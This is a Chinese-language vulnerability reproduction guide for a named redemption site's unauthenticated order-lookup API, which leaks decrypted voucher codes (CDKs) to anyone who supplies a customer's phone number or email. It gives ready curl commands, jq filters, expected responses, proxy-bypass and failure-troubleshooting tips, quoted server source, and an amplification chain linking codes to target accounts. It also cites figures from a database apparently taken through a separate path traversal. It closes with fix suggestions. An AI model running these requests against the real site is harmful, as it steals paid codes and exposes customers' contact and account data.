# 兑换域 POST /api/orders/lookup 零鉴权凭 contact 下发已履约订单 CDK 明文

## 0. 一句话原理

兑换承载域的订单查询接口 `POST /api/orders/lookup` 不做任何会话 / 签名 / 归属校验，`contact` 是唯一「凭据」。
服务端按 contact 命中订单后，对 **status=已履约 且 inventory_code_id 非空** 的订单执行
`decrypt(inventory_codes.ciphertext)`（AES-256-GCM），把解出的兑换凭证明文放进 `cardCode` 字段直接下发。

等于把「CDK 明文解密器」以 HTTP 接口形式开在公网：零凭据 + 一个手机号/邮箱 = 该联系方式下全部已履约订单的卡密明文。

## 1. 前置条件

- 兑换域公网 443 可达（本任务为 `https://cdk.apengai.cn`）。
  归属确认：主站 `/api/site-config` 的 `redeemUrl`，或 `payment-result.js` 里的 `let redeemUrl='...'`。
- 零账号 / 零 Cookie / 零 Token / 零 Authorization。
- 一个真实下单 contact（手机号或邮箱）。服务端 `cleanContact()` 只做 `trim + lower`，
  `validContact()` 仅排除中文字符，**不校验格式完整性与归属** —— 短串/前缀也能命中
  （同源主站实测 `{"contact":"1"}` 即返回真实订单列表）。
- 必须直连：`curl -sS -k --noproxy '*'`（走本地/平台 mitm 代理会被改写或 TLS EOF，是本类站最大假阴性来源）。
- 授权范围内使用；`lookup` 有限流（约 20s 恢复），串行 ≥1s，遇 429 立即停手，勿压测。

## 2. 复现（两条请求即可定性）

### 2.1 主判据：零凭据命中 → cardCode 明文

```bash
H=https://cdk.apengai.cn
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' -A "$UA" \
  -X POST "$H/api/orders/lookup" \
  -H 'Content-Type: application/json' \
  --data-binary '{"contact":"<真实下单手机号或邮箱>"}' \
  -D - -o lookup.json -w '\nHTTP=%{http_code} SIZE=%{size_download}\n'
```

期望（实测形态）：

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 8911

{"items":[
  {"orderNo":"GP261011...","status":"cancelled",...},
  {"orderNo":"GP26091116E1A8F1BD69AA59","planName":"ChatGPT Plus","amount":145,
   "status":"<已履约状态值>","cardCode":"APG-40……（39B 明文）"},
  {"orderNo":"GP26090910B13EE0EE64E497","status":"<已履约状态值>","cardCode":"PH-PLU……（32B 明文）"},
  {"orderNo":"GP26090917DD7CDE4C3A6C79","status":"<已履约状态值>","cardCode":"GPTPLUS……（9B 明文）"}
]}
```

共 28 条 item，其中 3 条已履约订单带 `cardCode` 明文。

> 注：本次实测响应中该状态字段回显为一串异常字面值（形如 `fufile path validationlled`，疑似字符串被污染/替换）。
> **判读时不要死抠状态字符串**：直接用 `jq` 过滤 `cardCode` 是否存在即可，语义等价于「已履约且已绑定库存」。

```bash
# 只列带明文的条目，最稳的判据
jq -r '.items[] | select(.cardCode != null and .cardCode != "") | [.orderNo, .status, (.cardCode|length)] | @tsv' lookup.json
```

### 2.2 阴性对照：证明真查库、不是通配回显

```bash
curl -sS -k --noproxy '*' -A "$UA" \
  -X POST "$H/api/orders/lookup" \
  -H 'Content-Type: application/json' \
  --data-binary '{"contact":"zz-nonexist-9999@invalid"}' \
  -w '\nHTTP=%{http_code}\n'
```

期望：`HTTP/1.1 404` + `{"error":"未找到该联系方式下的订单"}`。

### 2.3 空值/格式门（可选，确认参数语义）

```bash
curl -sS -k --noproxy '*' -X POST "$H/api/orders/lookup" \
  -H 'Content-Type: application/json' --data-binary '{"contact":""}'
# 期望 400 {"error":"请输入有效的下单联系方式"}
```

## 3. 判据（缺一不可）

1. 不带任何 Cookie / Authorization 时，`POST /api/orders/lookup` 返回 `200` + `application/json` + `{"items":[...]}`；
2. `items[]` 中至少一条同时满足：订单状态为已履约形态 **且** `cardCode` 存在且为可读明文
   （形如 `APG-…` / `PH-…` / `GPTPLUS…`，长度 9–40B 不等）；
3. 阴性对照随机 contact → `404 {"error":"未找到该联系方式下的订单"}`；空 contact → `400`；
4. 同一 contact 连打两次，`cardCode` 内容一致（排除随机/拼接回显）；
5. 响应体积随命中订单数线性增长（本例 28 条 / 8911B）。

任一条不满足都不算成立；尤其 **只看 HTTP 200 不看 cardCode 字段**会把普通订单查询误判成本漏洞。

## 4. 服务端实现依据（源码层）

`server.js`（218096B，md5 `32f18125b2344a518df4e0645936b629`）L1141-1143：

```js
if (req.method === 'POST' && url.pathname === '/api/orders/lookup') {
  if (isLookupRateLimited(req)) return json(res, 429, ...);
  const input = await body(req), contact = cleanContact(input.contact);
  if (!validContact(contact)) return json(res, 400, ...);
  const rows = db.prepare(
    'SELECT o.id,o.order_no,o.contact,... FROM orders o LEFT JOIN plans p ... WHERE o.contact=? ORDER BY o.id DESC LIMIT 30'
  ).all(contact).map(expireOrder);
  ...
  if (row.status === '<已履约>' && row.inventory_code_id) {
    const code = db.prepare('SELECT ciphertext FROM inventory_codes WHERE id=?').get(row.inventory_code_id);
    if (code) out.cardCode = decrypt(code.ciphertext);
  }
}
```

配套函数 L147-148：

```js
function cleanContact(v){ return String(v == null ? '' : v).trim().toLowerCase(); }
function validContact(c){ return !!c && !/[\u4e00-\u9fa5]/.test(c); }   // 仅排除中文
```

结论：鉴权维度为零，contact 既不是秘密也不校验格式；`decrypt()` 的密钥就在服务端进程内，
调用方无需接触任何密钥即可拿到明文。

## 5. 影响面与放大链

离线库实测（同次路径穿越取得的 `gptplus.db` 交叉核对）：

| 表 | 规模 |
|---|---|
| `orders` | 729 行，distinct `contact` 631 个 |
| `inventory_codes` | 2775 行（local_cdk: delivered 366 / disabled 2360 / available 3 / reserved 28；external 18） |
| `cdk_redemption_tasks` | 2297 行（`target_email` 非空 2296） |

放大方式：

1. contact 可从客服邮箱、订单页、支付回跳、手机号段等处获得；服务端只做 trim+lower，前缀/短串即可命中；
2. 一旦命中，`LIMIT 30` 一次性返回该联系方式最近 30 单，已履约单全部带明文 `cardCode`；
3. 同一后端另一函数 `cdkLookup()` 暴露的 `POST /api/cdk/batch-lookup`（单请求 100 张，回显
   `targetEmail` / `processedAt` / `failureReason`）可作为「CDK → 归属账号」的批量验证器；
4. 两者组合即构成 **contact → 订单 → CDK 明文 → 充值目标账号** 的完整可复现链路，直接命中兑换凭证库与交付资金链路。

## 6. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但 items 里没有 `cardCode` | 打到了**主站**而非兑换域；主站同路径只返回订单基础字段（见 kb#27605） | 换成 `cdk.<主域>`；先用 `/api/site-config` 的 `redeemUrl` 确认 |
| `000` / TLS EOF / 响应被截断 | 走了本地或平台代理 | `--noproxy '*'`，或 `requests(trust_env=False)` |
| `400 {"error":"请输入有效的下单联系方式"}` | contact 为空或含中文 | 换纯 ASCII 手机号/邮箱 |
| `404 {"error":"未找到该联系方式下的订单"}` | contact 不匹配任何订单（业务分支，不是接口不存在） | 换真实 contact；先确认该单确实下过 |
| `429` | `isLookupRateLimited()` 触发（约 20s 窗口） | 停手等待，不要换 IP 连打 |
| 命中订单但无 `cardCode` | 该单未履约，或 `inventory_code_id` 为空 | 换其他 contact，或等订单履约后再查 |
| `405` / `404` | 用了 GET，或路由改名 | 必须 POST + JSON；从前端 bundle 重新提取路径 |
| 200 但 body 是 HTML | 路径不存在被 SPA fallback 吞掉 | 看 `Content-Type` 是否为 `application/json` |

## 7. 修复建议

1. `POST /api/orders/lookup` 增加会话或「订单号 + 一次性查询凭证」双因素校验，禁止仅凭 contact 读单；
2. `cardCode` 只在归属校验通过后单独下发，且默认掩码，取全文需二次验证；
3. contact 强制完整格式校验（手机号 11 位 / 合法邮箱），并做与下单行为绑定的频控；
4. `decrypt()` 不要在通用查询路径内联调用；把「解密」收敛到独立的最小权限服务，并记录审计。